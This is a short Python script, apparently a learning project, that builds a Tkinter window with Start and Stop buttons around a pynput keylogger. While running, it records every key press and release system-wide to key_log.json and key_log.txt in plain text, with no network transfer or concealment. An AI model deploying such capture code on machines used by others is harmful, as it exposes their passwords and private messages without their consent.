import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

keys_used = []
keys = ""
listener = None

def generate_text_log(key):
    with open('key_log.txt', "a") as f:
        f.write(key)

def generate_json_file(keys_used):
    with open('key_log.json', 'w') as key_log:
        json.dump(keys_used, key_log, indent=4)

def format_key(key):
    key = str(key)
    if key == 'Key.space':
        return ' '
    elif key == 'Key.enter':
        return '\n'
    elif key == 'Key.backspace':
        return '[BACKSPACE]'
    elif 'Key' in key:
        return f'[{key}]'
    else:
        return key.replace("'", "")

def on_press(key):
    global keys_used
    k = format_key(key)
    keys_used.append({"Pressed": k})
    generate_json_file(keys_used)

def on_release(key):
    global keys_used, keys
    k = format_key(key)
    keys_used.append({"Released": k})
    generate_json_file(keys_used)
    keys += k
    generate_text_log(k)

def start_keylogger():
    global listener
    listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    listener.start()
    label.config(text="Keylogger Running...\nSaving to key_log.txt")
    start_button.config(state='disabled')
    stop_button.config(state='normal')

def stop_keylogger():
    global listener
    if listener:
        listener.stop()
    label.config(text="Keylogger Stopped")
    start_button.config(state='normal')
    stop_button.config(state='disabled')

root = Tk()
root.title("Keylogger Project")

label = Label(root, text='Click Start to begin', anchor=CENTER)
label.pack(pady=10)

start_button = Button(root, text="Start", command=start_keylogger)
start_button.pack(side=LEFT, padx=20)

stop_button = Button(root, text="Stop", command=stop_keylogger, state='disabled')
stop_button.pack(side=RIGHT, padx=20)

root.geometry("300x150")
root.mainloop()
